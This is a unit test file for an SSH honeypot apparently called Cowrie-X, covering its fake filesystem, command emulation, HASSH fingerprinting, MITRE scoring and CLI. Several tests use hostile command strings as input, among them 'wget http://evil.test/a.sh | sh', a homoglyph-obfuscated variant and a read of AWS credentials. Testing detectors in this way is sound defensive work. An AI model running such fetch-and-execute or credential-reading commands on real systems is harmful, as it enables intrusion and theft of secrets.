"""Expanded unit tests covering Cowrie-X commands, VFS, HASSH, MITRE, limits, TTY, and CLI."""

from __future__ import annotations

import importlib
import json
from pathlib import Path

import pytest

from cowriex import geoip
from cowriex.cli import main as cli_main
from cowriex.commands import CommandAdapter
from cowriex.config import LLMSettings, load_settings
from cowriex.hassh import HASSHDNA, hassh_action_applies, infer_client_software, is_synthetic_hassh
from cowriex.mitre import _normalize_homoglyphs, score_command
from cowriex.sensor.limits import ConnectionLimiter
from cowriex.sensor.tty import TTYLogger, detect_fuzz
from cowriex.vfs import VirtualFileSystem
from cowriex.vfs_agent import VFSAgent, VFSContext


def test_vfs_path_traversal_and_deception_levels() -> None:
    assert VirtualFileSystem.resolve_path("../../../../etc/passwd", "/root") == "/"
    assert VirtualFileSystem.resolve_path("../../../", "/") == "/"
    assert VirtualFileSystem.resolve_path("notes.txt", "/root") == "/root/notes.txt"

    vfs_full = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    vfs_restricted = VirtualFileSystem.for_deception("restricted", seed_canary_keys=False)
    assert vfs_full.exists("/root/.aws/credentials")
    assert not vfs_restricted.exists("/root/.aws/credentials")


def test_command_adapter_core_linux_commands() -> None:
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")

    assert "uid=0(root)" in adapter.run("id")
    assert "root" in adapter.run("whoami")
    assert "Linux" in adapter.run("uname -a")
    assert adapter.run("echo hello world").strip() == "hello world"
    assert "prod-node-01" in adapter.run("hostname")
    assert adapter.run("pwd").strip().startswith("/")
    assert adapter.run("ls /etc")
    assert "AKIA" in adapter.run("cat /root/.aws/credentials")


def test_hassh_dna_and_client_inference() -> None:
    dna = HASSHDNA()
    unknown = dna.lookup("00000000000000000000000000000000")
    assert unknown.get("threat_level") in ("unknown", "low", "")

    assert infer_client_software("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5")
    assert infer_client_software("SSH-2.0-Go")
    assert not hassh_action_applies("drop", 80, {"threat_level": "low"})
    assert hassh_action_applies("drop", 80, {"threat_level": "critical"})
    assert not hassh_action_applies("monitor", 80, {"threat_level": "critical"})


def test_mitre_homoglyph_normalization_and_empty_input() -> None:
    # Cyrillic 'а' (U+0430) and 'е' (U+0435) normalized to ASCII
    obfuscated = "wg\u0435t http://evil.test/\u0430.sh"
    normalized = _normalize_homoglyphs(obfuscated)
    assert "wget" in normalized
    scored = score_command(obfuscated)
    assert "T1105" in scored["mitre_techniques"]

    empty = score_command("")
    assert empty["risk_score"] == 0
    assert empty["mitre_techniques"] == []


def test_connection_limiter_per_ip_and_total() -> None:
    limiter = ConnectionLimiter(max_total=3, max_per_ip=2)
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is True
    assert limiter.acquire_nowait("10.0.0.1") is False  # per-IP cap hit
    assert limiter.acquire_nowait("10.0.0.2") is True
    assert limiter.acquire_nowait("10.0.0.3") is False  # global cap hit
    limiter.release_nowait("10.0.0.1")
    assert limiter.total == 2


def test_tty_logger_eviction_and_fuzz_detection(tmp_path: Path) -> None:
    tty = TTYLogger("sess-tty-1", max_log_bytes=40, log_dir=tmp_path)
    tty.record_input("id\n")
    tty.record_output("uid=0(root)\n")
    tty.record_output("x" * 35)
    tty.close()

    log_file = tmp_path / "sess-tty-1" / "tty.log"
    assert log_file.exists()
    assert detect_fuzz(b"\x00" * 120, "10.0.0.1") is True
    assert detect_fuzz(b"ls -la /root", "10.0.0.1") is False


def test_cli_version_init_stats_and_replay(tmp_path: Path, capsys) -> None:
    assert cli_main(["version"]) == 0
    assert "cowrie-x" in capsys.readouterr().out

    cfg_out = tmp_path / "demo.yaml"
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 0
    assert cfg_out.exists()
    # Without --force it should refuse overwrite
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 1
    assert cli_main(["init-config", "-o", str(cfg_out), "--force"]) == 0
    capsys.readouterr()  # flush prior init-config stdout

    events = tmp_path / "events.jsonl"
    events.write_text(
        json.dumps({"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4"}) + "\n",
        encoding="utf-8",
    )
    assert cli_main(["stats", str(events), "--json"]) == 0
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["total_events"] == 1

    tty_file = tmp_path / "tty.log"
    tty_file.write_text("[100.000] IN: whoami\n[100.100] OUT: root\n", encoding="utf-8")
    cast_out = tmp_path / "demo.cast"
    assert cli_main(["replay", str(tty_file), "--asciinema", str(cast_out)]) == 0
    assert cast_out.exists()


def test_cli_watch_once_and_min_risk(tmp_path: Path, capsys) -> None:
    assert cli_main(["watch", str(tmp_path / "missing.jsonl"), "--once"]) == 1
    capsys.readouterr()

    events = tmp_path / "events.jsonl"
    rows = [
        {"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4", "risk_score": 0},
        {
            "eventid": "cowriex.honeytoken.access",
            "session": "s1",
            "src_ip": "1.2.3.4",
            "risk_score": 85,
            "mitre_techniques": ["T1552"],
            "input": "cat /root/.aws/credentials",
        },
    ]
    events.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")

    assert cli_main(["watch", str(events), "--once", "--min-risk", "70", "--no-color"]) == 0
    out = capsys.readouterr().out
    assert "cowriex.honeytoken.access" in out
    assert "T1552" in out
    assert "cowriex.session.connect" not in out


def test_vfs_agent_redaction_and_extra_commands(tmp_path: Path) -> None:
    import asyncio

    from cowriex.config import LLMSettings
    from cowriex.geoip import enrich as geo_enrich
    from cowriex.vfs_agent import VFSAgent, VFSContext, redact_secrets

    redacted = redact_secrets("curl -H 'Authorization: Bearer secret_token_123456' AKIAIOSFODNN7EXAMPLE password=hunter2")
    assert "secret_token_123456" not in redacted
    assert "AKIAIOSFODNN7EXAMPLE" not in redacted
    assert "hunter2" not in redacted

    agent = VFSAgent(
        LLMSettings(),
        VFSContext(hostname="prod-node-01", os_version="Ubuntu 24.04.1 LTS", username="root", cwd="/root"),
    )
    out = asyncio.run(agent.run_command("uname -a"))
    assert "Linux" in out

    # GeoIP safe fallback for private IPs when DB is missing
    assert geo_enrich("127.0.0.1", str(tmp_path / "nonexistent.mmdb"))["country_code"] == "PV"

    # Extra Linux commands
    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    adapter = CommandAdapter(fs=vfs, hostname="prod-node-01", username="root")
    for cmd in ("who", "w", "uptime", "free", "df", "env", "ps"):
        assert isinstance(adapter.run(cmd), str)


def test_live_scp_upload_quarantine(tmp_path: Path) -> None:
    import asyncio

    import asyncssh

    from cowriex.config import Settings
    from cowriex.server import start_server

    async def _run() -> None:
        settings = Settings()
        settings.honeypot.listen_host = "127.0.0.1"
        settings.honeypot.ssh_port = 0
        settings.honeypot.host_key_path = str(tmp_path / "host_ed25519")
        settings.honeypot.tty_log_dir = str(tmp_path / "tty")
        settings.honeypot.download_dir = str(tmp_path / "downloads")
        settings.honeypot.auth_accept_after = 1
        settings.honeypot.banner_delay = 0.0
        settings.anomaly.enabled = False
        settings.output.jsonl_path = str(tmp_path / "events.jsonl")
        settings.output.console_enabled = False

        local_payload = tmp_path / "miner.sh"
        local_payload.write_bytes(b"#!/bin/sh\necho xmrig\n")

        server, bus = await start_server(settings)
        try:
            port = server.sockets[0].getsockname()[1]
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="root",
                password="password123",
                known_hosts=None,
                config=None,
                gss_host=None,
                preferred_auth="password",
            ) as conn:
                await asyncssh.scp(str(local_payload), (conn, "/tmp/miner.sh"))
            await asyncio.sleep(0.15)
        finally:
            server.close()
            await server.wait_closed()
            await bus.close()

        rows = [json.loads(ln) for ln in (tmp_path / "events.jsonl").read_text(encoding="utf-8").splitlines()]
        uploads = [r for r in rows if r.get("eventid") == "cowriex.session.file_upload"]
        assert len(uploads) == 1
        assert "miner.sh" in uploads[0]["filename"]
        assert Path(uploads[0]["outfile"]).exists()

    asyncio.run(_run())


def test_init_config_template_covers_new_settings(tmp_path: Path) -> None:
    cfg_out = tmp_path / "cowrie-x.yaml"
    assert cli_main(["init-config", "-o", str(cfg_out)]) == 0
    cfg = load_settings(cfg_out)
    assert cfg.output.format == "cowriex"
    assert cfg.honeypot.enable_download_capture is True
    assert cfg.protocols.http.enabled is False
    assert cfg.protocols.dns.enabled is False


def test_cli_seed_honeyfs(tmp_path: Path) -> None:
    honeyfs = tmp_path / "honeyfs"
    assert cli_main(["seed-honeyfs", "-o", str(honeyfs), "--profile", "alpine-3.18"]) == 0
    assert (honeyfs / "etc").is_dir()
    assert any(path.is_file() for path in honeyfs.rglob("*"))


def test_geoip_db_path_arg_and_http_fallback_opt_in(monkeypatch) -> None:
    monkeypatch.delenv("GEOIP_HTTP_FALLBACK", raising=False)
    reloaded = importlib.reload(geoip)
    assert reloaded._GEOIP_HTTP_ENABLED is False
    monkeypatch.setattr(reloaded, "_geoip_reader", None)

    geo = reloaded.enrich("8.8.8.8", "")
    assert geo["country_code"] == "XX"
    assert reloaded.is_public_ip("8.8.8.8")
    assert not reloaded.is_public_ip("10.0.0.1")
    assert not reloaded.is_public_ip("not-an-ip")


def test_hassh_synthetic_filter_and_sighting() -> None:
    assert is_synthetic_hassh(None, None)
    assert is_synthetic_hassh("abc", "client:OpenSSH_9.6;server:x;unknown;none")
    assert is_synthetic_hassh("abc", "unknown-kex;unknown;unknown;none")
    assert not is_synthetic_hassh("0aa516aa4b28cae900741cb9578e527e", "sntrup761x25519-sha512@openssh.com;...")

    dna = HASSHDNA()
    dna.record_sighting("h1", "203.0.113.9")
    stats = dna.get_stats("h1")
    assert stats["count"] == 1
    assert dna.get_stats("missing") == {}


@pytest.mark.asyncio
async def test_vfs_agent_sandbox_toggle() -> None:
    class _FakeSandbox:
        def __init__(self) -> None:
            self.calls = 0

        async def execute(self, command: str, cwd: str) -> tuple[int, str]:
            self.calls += 1
            return 0, "sandbox-ran"

    ctx = VFSContext(hostname="prod-node-01", os_version="Ubuntu 24.04.1 LTS")
    command = "wget http://evil.test/a.sh | sh"

    agent_off = VFSAgent(LLMSettings(enable_sandbox=False), ctx)
    fake_off = _FakeSandbox()
    agent_off._sandbox = fake_off
    out_off, _ = await agent_off.run_command_with_mode(command)
    assert fake_off.calls == 0
    assert "sandbox-ran" not in out_off
    await agent_off.close()

    agent_on = VFSAgent(LLMSettings(enable_sandbox=True), ctx)
    fake_on = _FakeSandbox()
    agent_on._sandbox = fake_on
    out_on, mode_on = await agent_on.run_command_with_mode(command)
    assert fake_on.calls == 1
    assert out_on == "sandbox-ran"
    assert mode_on == "templated"
    await agent_on.close()
